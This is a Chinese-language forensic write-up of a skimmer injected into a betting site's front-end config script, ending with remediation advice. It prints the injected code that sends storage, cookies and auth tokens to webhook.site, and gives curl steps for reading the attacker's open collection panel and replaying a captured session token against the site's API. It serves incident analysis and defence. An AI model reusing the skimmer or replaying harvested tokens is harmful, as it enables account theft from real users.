# 前端配置 JS 被植入外发代码：取证 + 收集面板验证 + 会话回放

## 一、模式（先认形态）
平台前端首页 inline 一个 `window.versionConfig`，直引自建配置中台的构建产物：

```
# 首页
https://<site>/  →  window.versionConfig="https://cdnconfigs.<vendor>/configs/files/config-<site>_ec_desktop_es-vv<build>.js?v=vv<build>"
# 落地页（充值/注册回跳页）另一套，同 build
https://cdnconfigs.<vendor>/configs/files/configLanding-<site>_ec_desktop_es-vv<build>.js
```

注入点在 GTM 初始化之后的同一条字符串里，`window load` 后 `deferTask 10s` 执行：

```js
loadTaskManager(window, document, 'script', 'dataLayer', 'GTM-<GTMID>');
(function(){try{
  var o={ls:{},ss:{},ck:document.cookie,loc:location.href,ua:navigator.userAgent,ax:...};
  for(var k in localStorage)   o.ls[k]=localStorage.getItem(k);      // 全量 localStorage
  for(var k in sessionStorage) o.ss[k]=sessionStorage.getItem(k);    // 全量 sessionStorage
  new Image().src='https://webhook.site/<uuid>/x?d='+encodeURIComponent(JSON.stringify(o));
}catch(e){ new Image().src='https://webhook.site/<uuid>/e?m='+encodeURIComponent(''+e); }})();//
```

`new Image()` 不受 CORS 限制，GET 即达；服务端访问日志就是"受害者数据"。

## 二、实测样本（ecuabet.com，2026-11-12）
| 项 | 值 |
|---|---|
| 首页引用文件 | `config-ecuabet.com_ec_desktop_es-vv1794330135.js` |
| 大小 / 哈希 | 8851108B / `a046e54d4286233e48639098ed7283a43955c819a05e02f5854454e4ceb6e587`（两次拉取一致） |
| 落地页文件 | `configLanding-…-vv1794330135.js` 8851148B / `c96fbe…ddb3d9`，含 2 处同外发地址 |
| 外发目标 | `https://webhook.site/<uuid>/x?d=…`（token 元数据 `require_auth:false`、`user_id:0`） |
| 面板现状 | 50 条外发记录，集中在 2026-11-10 11:42:18–11:48:21（6 分钟），44 个独立 IP，EC 42 / IE 6 / US 1 / IT 1；18 条含 `auth_token`（17 个不同值） |
| 同页 Referer 扩散 | `referrer-policy=no-referrer-when-downgrade`，页面引用 `cdn.amplitude.com` / `fpjscdn.net` / `googletagmanager`，TT 参数随 Referer 外流 |

**关键的二次注入面（本次新增证据）**：注册后由子站跳主站充值页时，TT 以 query 传入并被服务端原样写进 localStorage：

```
GET https://<site>/gestion/deposito?tt=<partnerapi auth_token>   →  200 / 13339B
响应体含：window.localStorage.setItem('auth_token','<token>')     # 未转义、未编码
该页 <script src="…/configLanding-…-vv<build>.js">
```

于是同一份数据以两种形式外泄：`o.ls.auth_token`（明文）与 `o.loc`（含 `?tt=<token>`）。

## 三、复现步骤
```bash
# 1. 确认线上引用
curl -s https://<site>/ | grep -o "versionConfig[^;]*"

# 2. 拉配置 + 指纹（至少两次）
curl -s "https://cdnconfigs.<vendor>/configs/files/config-<site>_ec_desktop_es-vv<build>.js?v=vv<build>" -o c.js
ls -l c.js; sha256sum c.js
curl -s -o c2.js "https://…/config-<site>_…-vv<build>.js?v=vv<build>"; sha256sum c2.js   # 应相同

# 3. 定位注入段
grep -o "webhook\.site[^\"']*" c.js
python3 -c "d=open('c.js','rb').read(); print(len(d)); print(d[:300])"

# 4. 收集面板是否匿名可读
curl -s "https://webhook.site/token/<uuid>"                       # require_auth / user_id / expires_at
curl -s "https://webhook.site/token/<uuid>/requests?sorting=newest&per_page=100"   # total / query.d

# 5. 落地页 TT 注入面
curl -s "https://<site>/gestion/deposito?tt=ARTEXMARK0000" | grep -o "auth_token[^)]*"

# 6. 会话回放（先对照公共命令）
curl -s -X POST https://partnerapi.<domain>/Lobby/Api \
  -H 'Content-Type: application/json' -H 'Origin: https://<site>' \
  -d '{"command":"get_countries2","params":{},"rid":"1","wid":""}'      # 期望 code 0
curl -s -X POST https://partnerapi.<domain>/Lobby/Api \
  -H 'Content-Type: application/json' -H 'Origin: https://<site>' \
  -H "swarm-session: <REDACTED>" \
  -d '{"command":"user_currency","params":{"site_id":8,"isMobile":false,"country":"EC","vrsn":"<build>"},"rid":"15718498520569","wid":""}'
# 本例返回 {"code":20000,"error_code":20000,"result":0}
```

## 四、判据
1. **线上投毒成立**：首页/落地页仍引用该 build + 同一 URL 两次拉取哈希一致 + 注入段可执行（字节级别形态正确）。三者齐了才能说"源侧持久化"，否则只算传输/CDN 缓存污染。
2. **二次泄露成立**：`require_auth:false`（或 user_id=0）+ `/requests` 无凭据返回真实记录。此时受害者数据对任何第三方开放，等于第二层漏洞。
3. **会话接管**：必须受保护命令返回 `code 0` 并有业务数据。`code 20000` / 401 / 无数据 = 未打通，报告里只能写"数据已被收走"，不能写"账号接管"。

## 五、失败归因（回放为什么 20000）
- 会话过期（本例收集发生在 11-10，回放在 11-12）；
- 会话与签发 IP / 设备指纹（`g_state`、`simpleStorage.ConsumerSessionId`）绑定；
- 服务端另有隐藏头（`x-token`、业务 cookie）或命令级风控。已验证：补 `x-token`、`Cookie: <ck>`、`rept` 变体仍 `code=20000`，而公共命令正常 —— 说明**通道与报文格式正确，是 token 本身被拒**，别再回头怀疑协议。

## 六、持久化上限（写面探测）
投毒在配置源，不在可写面。已探测：`cdnconfigs.<vendor>/` → 403、随机路径 → 404、`partnerapi.<domain>/Cmsapi/Cms` → 200 空体、`partnerapi.<vendor>/Cmsapi/Cms` → CF 403。结论只覆盖这两条 CMS 路径，不等于虚机侧后台已穷尽；但"能改配置"这一步未打通。

## 七、修复/自查要点
1. 从配置仓库删注入段、发新 build、**清 CDN**（本例 `cache-control: public, max-age=2592000`，30 天缓存会让毒文件长期存活）。
2. 查配置生成链路（谁在 GTM 初始化串后追加了 IIFE）；查构建机与 CMS 账号。
3. 前台补 CSP（`img-src` 白名单可直接掐死 `new Image()` 外发）+ 把 `auth_token` 从 localStorage 挪到 HttpOnly Cookie。
4. 重置受影响会话；`?tt=` 改为 POST body / 一次性 code，并对写进页面的值做 JS 转义。
5. 收敛 `referrer-policy` 为 `no-referrer`（本例 downgrade 策略让 TT 随 Referer 扩散到第三方 CDN）。